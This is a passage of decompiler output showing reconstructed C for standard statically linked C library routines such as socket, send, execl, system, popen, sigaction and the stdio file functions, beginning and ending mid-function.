    goto LAB_00107003;
  }
LAB_00107001:
  uVar20 = 0;
LAB_00107003:
  if (local_10 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return uVar20;
}


// ---------------------------------------------------------
// Function: recv @ 001072b0
// ---------------------------------------------------------

ssize_t recv(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = recvfrom(__fd,__buf,__n,__flags,(sockaddr *)0x0,(socklen_t *)0x0);
  return sVar1;
}


// ---------------------------------------------------------
// Function: recvfrom @ 001072c0
// ---------------------------------------------------------

ssize_t recvfrom(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t *__addr_len)

{
  undefined8 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x2d,(long)__fd,__buf,__n,(long)__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}


// ---------------------------------------------------------
// Function: send @ 001072f0
// ---------------------------------------------------------

ssize_t send(int __fd,void *__buf,size_t __n,int __flags)

{
  ssize_t sVar1;
  
  sVar1 = sendto(__fd,__buf,__n,__flags,(sockaddr *)0x0,0);
  return sVar1;
}


// ---------------------------------------------------------
// Function: sendto @ 00107300
// ---------------------------------------------------------

ssize_t sendto(int __fd,void *__buf,size_t __n,int __flags,sockaddr *__addr,socklen_t __addr_len)

{
  undefined8 uVar1;
  ssize_t sVar2;
  
  uVar1 = __syscall_cp(0x2c,(long)__fd,__buf,__n,(long)__flags,__addr,__addr_len);
  sVar2 = __syscall_ret(uVar1);
  return sVar2;
}


// ---------------------------------------------------------
// Function: setsockopt @ 00107340
// ---------------------------------------------------------

int setsockopt(int __fd,int __level,int __optname,void *__optval,socklen_t __optlen)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x36,(long)__level,(long)__optname,__optval,__optlen,0);
  return iVar1;
}


// ---------------------------------------------------------
// Function: socket @ 00107370
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x0010739a) */
/* WARNING: Removing unreachable block (ram,0x001073a2) */
/* WARNING: Removing unreachable block (ram,0x001073c7) */
/* WARNING: Removing unreachable block (ram,0x001073cf) */
/* WARNING: Removing unreachable block (ram,0x001073e3) */
/* WARNING: Removing unreachable block (ram,0x001073e8) */
/* WARNING: Removing unreachable block (ram,0x00107410) */

int socket(int __domain,int __type,int __protocol)

{
  int iVar1;
  undefined8 in_RCX;
  
  syscall();
  iVar1 = __syscall_ret(0x29,(long)__type,(long)__protocol,in_RCX,0x29,0);
  return iVar1;
}


// ---------------------------------------------------------
// Function: execl @ 00107420
// ---------------------------------------------------------

int execl(char *__path,char *__arg,...)

{
  long lVar1;
  int iVar2;
  ulong uVar3;
  char **ppcVar4;
  char **ppcVar5;
  undefined8 in_RCX;
  long *plVar6;
  uint uVar7;
  undefined8 in_RDX;
  ulong uVar8;
  undefined8 *puVar9;
  undefined8 in_R8;
  undefined8 in_R9;
  char **__argv;
  long in_FS_OFFSET;
  undefined8 uStack_60;
  undefined4 local_58;
  undefined1 uStack_51;
  undefined1 *local_50;
  long *local_48;
  long local_40;
  long local_38 [6];
  
  local_38[2] = in_RDX;
  uVar8 = 1;
  local_38[3] = in_RCX;
  local_38[4] = in_R8;
  local_38[5] = in_R9;
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  uVar3 = 0x10;
  while (plVar6 = (long *)&stack0x00000008, (uint)uVar3 < 0x30) {
    uVar7 = (int)uVar8 + 1;
    if (*(long *)((long)local_38 + uVar3) == 0) goto LAB_001074b8;
    uVar8 = (ulong)(int)uVar7;
    uVar3 = (ulong)((uint)uVar3 + 8);
  }
  do {
    iVar2 = (int)uVar8;
    uVar7 = iVar2 + 1;
    uVar8 = (ulong)uVar7;
    lVar1 = *plVar6;
    plVar6 = plVar6 + 1;
  } while (lVar1 != 0);
  uVar8 = (ulong)iVar2;
LAB_001074b8:
  local_50 = &stack0x00000008;
  lVar1 = -((long)(int)uVar7 * 8 + 0xfU & 0xfffffffffffffff0);
  local_48 = local_38;
  local_58 = 0x10;
  __argv = (char **)((ulong)(&uStack_51 + lVar1) & 0xfffffffffffffff8);
  *(char **)((ulong)(&uStack_51 + lVar1) & 0xfffffffffffffff8) = __arg;
  if ((int)uVar8 != 1) {
    ppcVar5 = __argv + 1;
    uVar3 = 0x10;
    do {
      puVar9 = (undefined8 *)&stack0x00000008;
      if (0x2f < (uint)uVar3) goto LAB_00107540;
      ppcVar4 = ppcVar5 + 1;
      *ppcVar5 = *(char **)((long)local_48 + uVar3);
      ppcVar5 = ppcVar4;
      uVar3 = (ulong)((uint)uVar3 + 8);
    } while (__argv + (ulong)((int)uVar8 - 2) + 2 != ppcVar4);
  }
LAB_00107557:
  __argv[uVar8] = (char *)0x0;
  *(undefined8 *)((long)&uStack_60 + lVar1) = 0x107567;
  iVar2 = execv(__path,__argv);
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar2;
  }
                    /* WARNING: Subroutine does not return */
  *(undefined **)((long)&uStack_60 + lVar1) = &UNK_0010757d;
  __stack_chk_fail();
LAB_00107540:
  do {
    ppcVar4 = ppcVar5 + 1;
    *ppcVar5 = (char *)*puVar9;
    ppcVar5 = ppcVar4;
    puVar9 = puVar9 + 1;
  } while (__argv + (ulong)((int)uVar8 - 2) + 2 != ppcVar4);
  goto LAB_00107557;
}


// ---------------------------------------------------------
// Function: execv @ 00107580
// ---------------------------------------------------------

int execv(char *__path,char **__argv)

{
  int iVar1;
  
  iVar1 = execve(__path,__argv,environ);
  return iVar1;
}


// ---------------------------------------------------------
// Function: execve @ 00107590
// ---------------------------------------------------------

int execve(char *__path,char **__argv,char **__envp)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x3b);
  return iVar1;
}


// ---------------------------------------------------------
// Function: system @ 001075b0
// ---------------------------------------------------------

int system(char *__command)

{
  int iVar1;
  __pid_t _Var2;
  int *piVar3;
  long lVar4;
  ulong *puVar5;
  long in_FS_OFFSET;
  __pid_t local_490;
  int local_48c;
  char *local_488;
  undefined *puStack_480;
  char *local_478;
  undefined8 uStack_470;
  sigset_t local_468;
  sigset_t local_3e8;
  _union_1457 local_368;
  sigset_t local_360;
  _union_1457 local_2c8 [20];
  _union_1457 local_228 [20];
  posix_spawnattr_t local_188;
  long local_30;
  
  local_30 = *(long *)(in_FS_OFFSET + 0x28);
  local_368 = (_union_1457)0x1;
  local_48c = -1;
  lVar4 = 0x12;
  puVar5 = local_360.__val;
  for (; lVar4 != 0; lVar4 = lVar4 + -1) {
    *puVar5 = 0;
    puVar5 = puVar5 + 1;
  }
  pthread_testcancel();
  iVar1 = 1;
  if (__command != (char *)0x0) {
    sigaction(2,(sigaction *)&local_368,(sigaction *)local_2c8);
    sigaction(3,(sigaction *)&local_368,(sigaction *)local_228);
    sigaddset(&local_360,0x11);
    sigprocmask(0,&local_360,&local_468);
    sigemptyset(&local_3e8);
    if (local_2c8[0].sa_handler != (__sighandler_t)0x1) {
      sigaddset(&local_3e8,2);
    }
    if (local_228[0].sa_handler != (__sighandler_t)0x1) {
      sigaddset(&local_3e8,3);
    }
    posix_spawnattr_init(&local_188);
    posix_spawnattr_setsigmask(&local_188,&local_468);
    posix_spawnattr_setsigdefault(&local_188,&local_3e8);
    posix_spawnattr_setflags(&local_188,0xc);
    uStack_470 = 0;
    local_488 = PTR_DAT_00117e10;
    puStack_480 = &DAT_0011513c;
    local_478 = __command;
    iVar1 = posix_spawn(&local_490,"/bin/sh",(posix_spawn_file_actions_t *)0x0,&local_188,&local_488
                        ,environ);
    posix_spawnattr_destroy(&local_188);
    if (iVar1 == 0) {
      do {
        _Var2 = waitpid(local_490,&local_48c,0);
        if (-1 < _Var2) break;
        piVar3 = __errno_location();
      } while (*piVar3 == 4);
      sigaction(2,(sigaction *)local_2c8,(sigaction *)0x0);
      sigaction(3,(sigaction *)local_228,(sigaction *)0x0);
      sigprocmask(2,&local_468,(sigset_t *)0x0);
      iVar1 = local_48c;
    }
    else {
      sigaction(2,(sigaction *)local_2c8,(sigaction *)0x0);
      sigaction(3,(sigaction *)local_228,(sigaction *)0x0);
      sigprocmask(2,&local_468,(sigset_t *)0x0);
      piVar3 = __errno_location();
      *piVar3 = iVar1;
      iVar1 = local_48c;
    }
  }
  if (local_30 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return iVar1;
}


// ---------------------------------------------------------
// Function: waitpid @ 00107820
// ---------------------------------------------------------

__pid_t waitpid(__pid_t __pid,int *__stat_loc,int __options)

{
  undefined8 uVar1;
  __pid_t _Var2;
  
  uVar1 = __syscall_cp(0x3d,(long)__pid,__stat_loc,(long)__options,0,0,0);
  _Var2 = __syscall_ret(uVar1);
  return _Var2;
}


// ---------------------------------------------------------
// Function: __get_handler_set @ 00107850
// ---------------------------------------------------------

void __get_handler_set(void *param_1)

{
  memcpy(param_1,&handler_set,8);
  return;
}


// ---------------------------------------------------------
// Function: __libc_sigaction @ 00107870
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00107965) */

void __libc_sigaction(int param_1,ulong *param_2,long param_3)

{
  long in_FS_OFFSET;
  undefined1 local_50 [8];
  undefined8 local_48;
  long local_20;
  
  local_20 = *(long *)(in_FS_OFFSET + 0x28);
  if (param_2 == (ulong *)0x0) {
    if (param_3 == 0) {
      syscall();
      goto LAB_0010798b;
    }
  }
  else {
    if (1 < *param_2) {
      LOCK();
      (&handler_set)[(ulong)(long)(param_1 + -1) >> 6] =
           (&handler_set)[(ulong)(long)(param_1 + -1) >> 6] | 1L << ((byte)(param_1 + -1) & 0x3f);
      UNLOCK();
      if ((DAT_00118501 == '\0') && (unmask_done == 0)) {
        local_48 = 0x300000000;
        syscall();
        unmask_done = 1;
      }
      if ((param_2[0x11] & 0x10000000) == 0) {
        __eintr_valid_flag = 1;
        LOCK();
        UNLOCK();
      }
    }
    memcpy(local_50,param_2 + 1,8);
    if (param_3 == 0) {
      syscall();
      goto LAB_0010798b;
    }
  }
  syscall();
LAB_0010798b:
  __syscall_ret(0xd);
  if (local_20 == *(long *)(in_FS_OFFSET + 0x28)) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: sigaction @ 00107a40
// ---------------------------------------------------------

int sigaction(int __sig,sigaction *__act,sigaction *__oact)

{
  int iVar1;
  int *piVar2;
  long in_FS_OFFSET;
  undefined1 local_18 [8];
  long local_10;
  
  local_10 = *(long *)(in_FS_OFFSET + 0x28);
  if ((__sig - 0x20U < 3) || (0x3f < __sig - 1U)) {
    piVar2 = __errno_location();
    *piVar2 = 0x16;
    iVar1 = -1;
  }
  else {
    if (__sig != 6) {
      if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
        iVar1 = __libc_sigaction();
        return iVar1;
      }
      goto LAB_00107b12;
    }
    __block_all_sigs(local_18);
    __lock(&__abort_lock);
    iVar1 = __libc_sigaction(6,__act,__oact);
    __unlock(&__abort_lock);
    __restore_sigs(local_18);
  }
  if (local_10 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
LAB_00107b12:
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: sigaddset @ 00107b20
// ---------------------------------------------------------

int sigaddset(sigset_t *__set,int __signo)

{
  int *piVar1;
  
  if ((__signo - 1U < 0x40) && (2 < __signo - 0x20U)) {
    __set->__val[0] = __set->__val[0] | 1L << ((byte)(__signo - 1U) & 0x3f);
    return 0;
  }
  piVar1 = __errno_location();
  *piVar1 = 0x16;
  return -1;
}


// ---------------------------------------------------------
// Function: sigemptyset @ 00107b60
// ---------------------------------------------------------

int sigemptyset(sigset_t *__set)

{
  __set->__val[0] = 0;
  return 0;
}


// ---------------------------------------------------------
// Function: sigprocmask @ 00107b70
// ---------------------------------------------------------

int sigprocmask(int __how,sigset_t *__set,sigset_t *__oset)

{
  int iVar1;
  int *piVar2;
  
  iVar1 = pthread_sigmask(__how,__set,__oset);
  if (iVar1 != 0) {
    piVar2 = __errno_location();
    *piVar2 = iVar1;
    iVar1 = -1;
  }
  return iVar1;
}


// ---------------------------------------------------------
// Function: __restore_rt @ 00107ba7
// ---------------------------------------------------------

/* WARNING: Unknown calling convention -- yet parameter storage is locked */

void __restore_rt(void)

{
  undefined4 in_ESI;
  
  syscall();
  syscall();
  __syscall_ret(0x5a,in_ESI);
  return;
}


// ---------------------------------------------------------
// Function: chmod @ 00107bb0
// ---------------------------------------------------------

int chmod(char *__file,__mode_t __mode)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x5a,__mode);
  return iVar1;
}


// ---------------------------------------------------------
// Function: mkdir @ 00107bd0
// ---------------------------------------------------------

int mkdir(char *__path,__mode_t __mode)

{
  int iVar1;
  
  syscall();
  iVar1 = __syscall_ret(0x53,__mode);
  return iVar1;
}


// ---------------------------------------------------------
// Function: dummy @ 00107bf0
// ---------------------------------------------------------

void dummy(void)

{
  return;
}


// ---------------------------------------------------------
// Function: fclose @ 00107c00
// ---------------------------------------------------------

int fclose(FILE *__stream)

{
  _IO_FILE *p_Var1;
  uint uVar2;
  uint uVar3;
  int iVar4;
  long *plVar5;
  
  if (*(int *)((long)&__stream->_lock + 4) < 0) {
    uVar2 = fflush_unlocked(__stream);
    uVar3 = (*(code *)__stream->_IO_read_base)(__stream);
    uVar2 = uVar2 | uVar3;
  }
  else {
    iVar4 = __lockfile();
    uVar2 = fflush_unlocked(__stream);
    uVar3 = (*(code *)__stream->_IO_read_base)(__stream);
    uVar2 = uVar2 | uVar3;
    if (iVar4 != 0) {
      __unlockfile(__stream);
    }
  }
  if ((__stream->_flags & 1) != 0) {
    return uVar2;
  }
  dummy(__stream);
  plVar5 = (long *)__ofl_lock();
  p_Var1 = __stream->_chain;
  if (p_Var1 != (_IO_FILE *)0x0) {
    iVar4 = __stream->_flags2;
    p_Var1->_fileno = __stream->_fileno;
    p_Var1->_flags2 = iVar4;
  }
  if (*(long *)&__stream->_fileno != 0) {
    *(_IO_FILE **)(*(long *)&__stream->_fileno + 0x68) = __stream->_chain;
  }
  if ((FILE *)*plVar5 == __stream) {
    *plVar5 = *(long *)&__stream->_fileno;
  }
  __ofl_unlock();
  free(__stream->__pad3);
  free(__stream);
  return uVar2;
}


// ---------------------------------------------------------
// Function: fflush_unlocked @ 00107cd0
// ---------------------------------------------------------

int fflush_unlocked(FILE *__stream)

{
  FILE *__stream_00;
  int iVar1;
  uint uVar2;
  uint uVar3;
  undefined8 *puVar4;
  
  if (__stream != (FILE *)0x0) {
    iVar1 = 0;
    if (-1 < *(int *)((long)&__stream->_lock + 4)) {
      iVar1 = __lockfile();
    }
    if ((__stream->_IO_write_ptr == __stream->_IO_buf_base) ||
       ((*(code *)__stream->_IO_save_base)(__stream,0,0), __stream->_IO_write_ptr != (char *)0x0)) {
      if (__stream->_IO_read_ptr != __stream->_IO_read_end) {
        (*(code *)__stream->_IO_backup_base)
                  (__stream,(long)__stream->_IO_read_ptr - (long)__stream->_IO_read_end,1);
      }
      __stream->_IO_buf_base = (char *)0x0;
      __stream->_IO_write_base = (char *)0x0;
      __stream->_IO_write_ptr = (char *)0x0;
      __stream->_IO_read_ptr = (char *)0x0;
      __stream->_IO_read_end = (char *)0x0;
      if (iVar1 != 0) {
        __unlockfile(__stream);
      }
      iVar1 = 0;
    }
    else {
      if (iVar1 != 0) {
        __unlockfile(__stream);
      }
      iVar1 = -1;
    }
    return iVar1;
  }
  uVar2 = 0;
  if (dummy != (FILE *)0x0) {
    uVar2 = fflush_unlocked(dummy);
  }
  if (dummy != (FILE *)0x0) {
    uVar3 = fflush_unlocked(dummy);
    uVar2 = uVar2 | uVar3;
  }
  puVar4 = (undefined8 *)__ofl_lock();
  __stream_00 = (FILE *)*puVar4;
  do {
    while( true ) {
      if (__stream_00 == (FILE *)0x0) {
        __ofl_unlock();
        return uVar2;
      }
      if (*(int *)((long)&__stream_00->_lock + 4) < 0) break;
      iVar1 = __lockfile(__stream_00);
      if (__stream_00->_IO_write_ptr != __stream_00->_IO_buf_base) {
        uVar3 = fflush_unlocked(__stream_00);
        uVar2 = uVar2 | uVar3;
      }
      if (iVar1 == 0) goto LAB_00107dcc;
      __unlockfile(__stream_00);
      __stream_00 = *(FILE **)&__stream_00->_fileno;
    }
    if (__stream_00->_IO_write_ptr != __stream_00->_IO_buf_base) {
      uVar3 = fflush_unlocked(__stream_00);
      uVar2 = uVar2 | uVar3;
    }
LAB_00107dcc:
    __stream_00 = *(FILE **)&__stream_00->_fileno;
  } while( true );
}


// ---------------------------------------------------------
// Function: fgets_unlocked @ 00107e40
// ---------------------------------------------------------

char * fgets_unlocked(char *__s,int __n,FILE *__stream)

{
  uint uVar1;
  int iVar2;
  void *pvVar3;
  ulong uVar4;
  char *pcVar5;
  byte *pbVar6;
  char *pcVar7;
  ulong uVar8;
  char *__dest;
  int iVar9;
  
  if (*(int *)((long)&__stream->_lock + 4) < 0) {
    iVar2 = 0;
    if (__n < 2) {
      *(uint *)&__stream->_lock = *(uint *)&__stream->_lock - 1 | *(uint *)&__stream->_lock;
LAB_00107fa1:
      if (__n != 1) {
        return (char *)0x0;
      }
      *__s = '\0';
      return __s;
    }
  }
  else {
    iVar2 = __lockfile(__stream);
    if (__n < 2) {
      *(uint *)&__stream->_lock = *(uint *)&__stream->_lock - 1 | *(uint *)&__stream->_lock;
      if (iVar2 != 0) {
        __unlockfile(__stream);
      }
      goto LAB_00107fa1;
    }
  }
  pcVar5 = __stream->_IO_read_ptr;
  pcVar7 = __stream->_IO_read_end;
  iVar9 = __n + -1;
  __dest = __s;
  if (pcVar5 == pcVar7) goto LAB_00107f77;
  while( true ) {
    pvVar3 = memchr(pcVar5,10,(long)pcVar7 - (long)pcVar5);
    pcVar5 = __stream->_IO_read_ptr;
    uVar4 = (ulong)iVar9;
    if (pvVar3 != (void *)0x0) break;
    uVar8 = (long)__stream->_IO_read_end - (long)pcVar5;
    if (uVar4 < uVar8) {
      uVar8 = uVar4;
    }
    memcpy(__dest,pcVar5,uVar8);
    __dest = __dest + uVar8;
    pbVar6 = (byte *)(__stream->_IO_read_ptr + uVar8);
    __stream->_IO_read_ptr = (char *)pbVar6;
    iVar9 = iVar9 - (int)uVar8;
    if (iVar9 == 0) goto LAB_00107ecc;
    if (pbVar6 == (byte *)__stream->_IO_read_end) goto LAB_00107f77;
    __stream->_IO_read_ptr = (char *)(pbVar6 + 1);
    uVar1 = (uint)*pbVar6;
    while( true ) {
      *__dest = (char)uVar1;
      __dest = __dest + 1;
      if (((char)uVar1 == '\n') || (iVar9 = iVar9 + -1, iVar9 == 0)) goto LAB_00107ecc;
      pcVar5 = __stream->_IO_read_ptr;
      pcVar7 = __stream->_IO_read_end;
      if (pcVar5 != pcVar7) break;
LAB_00107f77:
      uVar1 = __uflow(__stream);
      if ((int)uVar1 < 0) {
        pcVar5 = (char *)0x0;
        if ((__s == __dest) || ((__stream->_flags & 0x10) == 0)) goto LAB_00107ed9;
        goto LAB_00107ecc;
      }
    }
  }
  uVar8 = (long)pvVar3 + (1 - (long)pcVar5);
  if (uVar4 <= uVar8) {
    uVar8 = uVar4;
  }
  memcpy(__dest,pcVar5,uVar8);
  __stream->_IO_read_ptr = __stream->_IO_read_ptr + uVar8;
  __dest = __dest + uVar8;
LAB_00107ecc:
  pcVar5 = __s;
  if (__s != (char *)0x0) {
    *__dest = '\0';
  }
LAB_00107ed9:
  if (iVar2 == 0) {
    return pcVar5;
  }
  __unlockfile(__stream);
  return pcVar5;
}


// ---------------------------------------------------------
// Function: fopen @ 00108020
// ---------------------------------------------------------

FILE * fopen(char *__filename,char *__modes)

{
  uint uVar1;
  int __fd;
  char *pcVar2;
  FILE *pFVar3;
  int *piVar4;
  
  pcVar2 = strchr("rwa",(int)*__modes);
  if (pcVar2 == (char *)0x0) {
    piVar4 = __errno_location();
    *piVar4 = 0x16;
  }
  else {
    uVar1 = __fmodeflags(__modes);
    syscall();
    __fd = __syscall_ret(2,(long)(int)(uVar1 | 0x8000),0x1b6);
    if (-1 < __fd) {
      if ((uVar1 & 0x80000) != 0) {
        syscall();
      }
      pFVar3 = fdopen(__fd,__modes);
      if (pFVar3 != (FILE *)0x0) {
        return pFVar3;
      }
      syscall();
      return (FILE *)0x0;
    }
  }
  return (FILE *)0x0;
}


// ---------------------------------------------------------
// Function: fprintf @ 00108110
// ---------------------------------------------------------

int fprintf(FILE *__stream,char *__format,...)

{
  char in_AL;
  int iVar1;
  undefined8 in_RCX;
  undefined8 in_RDX;
  undefined8 in_R8;
  undefined8 in_R9;
  long in_FS_OFFSET;
  undefined8 in_XMM0_Qa;
  undefined8 in_XMM1_Qa;
  undefined8 in_XMM2_Qa;
  undefined8 in_XMM3_Qa;
  undefined8 in_XMM4_Qa;
  undefined8 in_XMM5_Qa;
  undefined8 in_XMM6_Qa;
  undefined8 in_XMM7_Qa;
  undefined4 local_d8;
  undefined4 local_d4;
  undefined1 *local_d0;
  undefined1 *local_c8;
  long local_c0;
  undefined1 local_b8 [16];
  undefined8 local_a8;
  undefined8 local_a0;
  undefined8 local_98;
  undefined8 local_90;
  undefined8 local_88;
  undefined8 local_78;
  undefined8 local_68;
  undefined8 local_58;
  undefined8 local_48;
  undefined8 local_38;
  undefined8 local_28;
  undefined8 local_18;
  
  if (in_AL != '\0') {
    local_88 = in_XMM0_Qa;
    local_78 = in_XMM1_Qa;
    local_68 = in_XMM2_Qa;
    local_58 = in_XMM3_Qa;
    local_48 = in_XMM4_Qa;
    local_38 = in_XMM5_Qa;
    local_28 = in_XMM6_Qa;
    local_18 = in_XMM7_Qa;
  }
  local_c0 = *(long *)(in_FS_OFFSET + 0x28);
  local_d0 = &stack0x00000008;
  local_d8 = 0x10;
  local_c8 = local_b8;
  local_d4 = 0x30;
  local_a8 = in_RDX;
  local_a0 = in_RCX;
  local_98 = in_R8;
  local_90 = in_R9;
  iVar1 = vfprintf(__stream,__format,&local_d8);
  if (local_c0 == *(long *)(in_FS_OFFSET + 0x28)) {
    return iVar1;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: fread_unlocked @ 001081d0
// ---------------------------------------------------------

size_t fread_unlocked(void *__ptr,size_t __size,size_t __n,FILE *__stream)

{
  char *__src;
  int iVar1;
  int iVar2;
  size_t sVar3;
  long lVar4;
  ulong uVar5;
  ulong uVar6;
  
  uVar6 = __size * __n;
  sVar3 = 0;
  if (__size != 0) {
    sVar3 = __n;
  }
  iVar1 = 0;
  if (-1 < *(int *)((long)&__stream->_lock + 4)) {
    iVar1 = __lockfile(__stream);
  }
  __src = __stream->_IO_read_ptr;
  *(uint *)&__stream->_lock = *(uint *)&__stream->_lock - 1 | *(uint *)&__stream->_lock;
  uVar5 = uVar6;
  if (__src != __stream->_IO_read_end) {
    uVar5 = (long)__stream->_IO_read_end - (long)__src;
    if (uVar6 < uVar5) {
      uVar5 = uVar6;
    }
    memcpy(__ptr,__src,uVar5);
    __stream->_IO_read_ptr = __stream->_IO_read_ptr + uVar5;
    __ptr = (void *)((long)__ptr + uVar5);
    uVar5 = uVar6 - uVar5;
  }
  while( true ) {
    if (uVar5 == 0) {
      if (iVar1 != 0) {
        __unlockfile(__stream);
      }
      return sVar3;
    }
    iVar2 = __toread(__stream);
    if ((iVar2 != 0) || (lVar4 = (*(code *)__stream->_IO_buf_end)(__stream,__ptr,uVar5), lVar4 == 0)
       ) break;
    __ptr = (void *)((long)__ptr + lVar4);
    uVar5 = uVar5 - lVar4;
  }
  if (iVar1 != 0) {
    __unlockfile(__stream);
  }
  return (uVar6 - uVar5) / __size;
}


// ---------------------------------------------------------
// Function: __fwritex @ 001082f0
// ---------------------------------------------------------

ulong __fwritex(void *param_1,ulong param_2,long param_3)

{
  int iVar1;
  long lVar2;
  ulong uVar3;
  ulong uVar4;
  void *__dest;
  size_t __n;
  
  lVar2 = *(long *)(param_3 + 0x20);
  if (lVar2 == 0) {
    iVar1 = __towrite(param_3);
    if (iVar1 != 0) {
      return 0;
    }
    lVar2 = *(long *)(param_3 + 0x20);
  }
  __dest = *(void **)(param_3 + 0x28);
  if ((ulong)(lVar2 - (long)__dest) < param_2) {
                    /* WARNING: Could not recover jumptable at 0x0010837b. Too many branches */
                    /* WARNING: Treating indirect jump as call */
    uVar4 = (**(code **)(param_3 + 0x48))(param_3,param_1,param_2);
    return uVar4;
  }
  uVar4 = param_2;
  __n = param_2;
  if (-1 < *(int *)(param_3 + 0x90)) {
    for (; uVar4 != 0; uVar4 = uVar4 - 1) {
      if (*(char *)((long)param_1 + (uVar4 - 1)) == '\n') {
        uVar3 = (**(code **)(param_3 + 0x48))(param_3,param_1);
        if (uVar3 < uVar4) {
          return uVar3;
        }
        __dest = *(void **)(param_3 + 0x28);
        param_1 = (void *)((long)param_1 + uVar4);
        __n = param_2 - uVar4;
        break;
      }
    }
  }
  memcpy(__dest,param_1,__n);
  *(long *)(param_3 + 0x28) = *(long *)(param_3 + 0x28) + __n;
  return param_2;
}


// ---------------------------------------------------------
// Function: fwrite @ 001083e0
// ---------------------------------------------------------

size_t fwrite(void *__ptr,size_t __size,size_t __n,FILE *__s)

{
  int iVar1;
  ulong uVar2;
  ulong uVar3;
  long lVar4;
  
  lVar4 = __size * __n;
  uVar3 = 0;
  if (__size != 0) {
    uVar3 = __n;
  }
  if (*(int *)((long)&__s->_lock + 4) < 0) {
    uVar2 = __fwritex(__ptr,lVar4,__s);
  }
  else {
    iVar1 = __lockfile(__s);
    uVar2 = __fwritex(__ptr,lVar4,__s);
    if (iVar1 != 0) {
      __unlockfile(__s);
    }
  }
  if (lVar4 - uVar2 != 0) {
    uVar3 = uVar2 / __size;
  }
  return uVar3;
}


// ---------------------------------------------------------
// Function: __ofl_lock @ 00108480
// ---------------------------------------------------------

undefined8 * __ofl_lock(void)

{
  __lock(&ofl_lock);
  return &ofl_head;
}


// ---------------------------------------------------------
// Function: __ofl_unlock @ 001084a0
// ---------------------------------------------------------

void __ofl_unlock(void)

{
  __unlock(&ofl_lock);
  return;
}


// ---------------------------------------------------------
// Function: pclose @ 001084b0
// ---------------------------------------------------------

/* WARNING: Removing unreachable block (ram,0x00108518) */

int pclose(FILE *__stream)

{
  long lVar1;
  long in_FS_OFFSET;
  undefined4 local_14;
  
  lVar1 = *(long *)(in_FS_OFFSET + 0x28);
  fclose(__stream);
  syscall();
  if (lVar1 != *(long *)(in_FS_OFFSET + 0x28)) {
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  return local_14;
}


// ---------------------------------------------------------
// Function: popen @ 00108540
// ---------------------------------------------------------

FILE * popen(char *__command,char *__modes)

{
  long lVar1;
  int iVar2;
  FILE *__stream;
  long *plVar3;
  int *piVar4;
  char *pcVar5;
  uint uVar6;
  uint __newfd;
  long in_FS_OFFSET;
  pid_t local_c4;
  int local_c0 [2];
  char *local_b8;
  undefined *puStack_b0;
  char *local_a8;
  undefined8 uStack_a0;
  posix_spawn_file_actions_t local_98;
  long local_40;
  
  local_40 = *(long *)(in_FS_OFFSET + 0x28);
  if (*__modes == 'r') {
    uVar6 = 0;
LAB_00108581:
    iVar2 = pipe2(local_c0,0x80000);
    if (iVar2 == 0) {
      __stream = fdopen(local_c0[(int)uVar6],__modes);
      if (__stream == (FILE *)0x0) {
        syscall();
        syscall();
      }
      else {
        __newfd = uVar6 ^ 1;
        iVar2 = posix_spawn_file_actions_init(&local_98);
        if (iVar2 == 0) {
          plVar3 = (long *)__ofl_lock();
          for (lVar1 = *plVar3; lVar1 != 0; lVar1 = *(long *)(lVar1 + 0x70)) {
            if ((*(int *)(lVar1 + 0x7c) != 0) &&
               (iVar2 = posix_spawn_file_actions_addclose(&local_98,*(int *)(lVar1 + 0x78)),
               iVar2 != 0)) goto LAB_00108626;
          }
          iVar2 = posix_spawn_file_actions_adddup2(&local_98,local_c0[(int)__newfd],__newfd);
          if (iVar2 == 0) {
            local_b8 = PTR_DAT_00117e20;
            puStack_b0 = &DAT_0011513c;
            uStack_a0 = 0;
            local_a8 = __command;
            iVar2 = posix_spawn(&local_c4,"/bin/sh",&local_98,(posix_spawnattr_t *)0x0,&local_b8,
                                environ);
            if (iVar2 == 0) {
              posix_spawn_file_actions_destroy(&local_98);
              *(pid_t *)((long)&__stream->_old_offset + 4) = local_c4;
              pcVar5 = strchr(__modes,0x65);
              if (pcVar5 == (char *)0x0) {
                fcntl(local_c0[(int)uVar6],2,0);
              }
              syscall();
              __ofl_unlock((long)local_c0[(int)__newfd]);
              goto LAB_001086cb;
            }
          }
          else {
LAB_00108626:
            iVar2 = 0xc;
          }
          __ofl_unlock();
          posix_spawn_file_actions_destroy(&local_98);
        }
        else {
          iVar2 = 0xc;
        }
        fclose(__stream);
        syscall();
        piVar4 = __errno_location();
        *piVar4 = iVar2;
      }
    }
  }
  else {
    uVar6 = 1;
    if (*__modes == 'w') goto LAB_00108581;
    piVar4 = __errno_location();
    *piVar4 = 0x16;
  }
  __stream = (FILE *)0x0;
LAB_001086cb:
  if (local_40 == *(long *)(in_FS_OFFSET + 0x28)) {
    return __stream;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}


// ---------------------------------------------------------
// Function: snprintf @ 001087a0
// ---------------------------------------------------------

int snprintf(char *__s,size_t __maxlen,char *__format,...)

{
  char in_AL;
  int iVar1;
  undefined8 in_RCX;
  undefined8 in_R8;
  undefined8 in_R9;
  long in_FS_OFFSET;
  undefined8 in_XMM0_Qa;
  undefined8 in_XMM1_Qa;
  undefined8 in_XMM2_Qa;
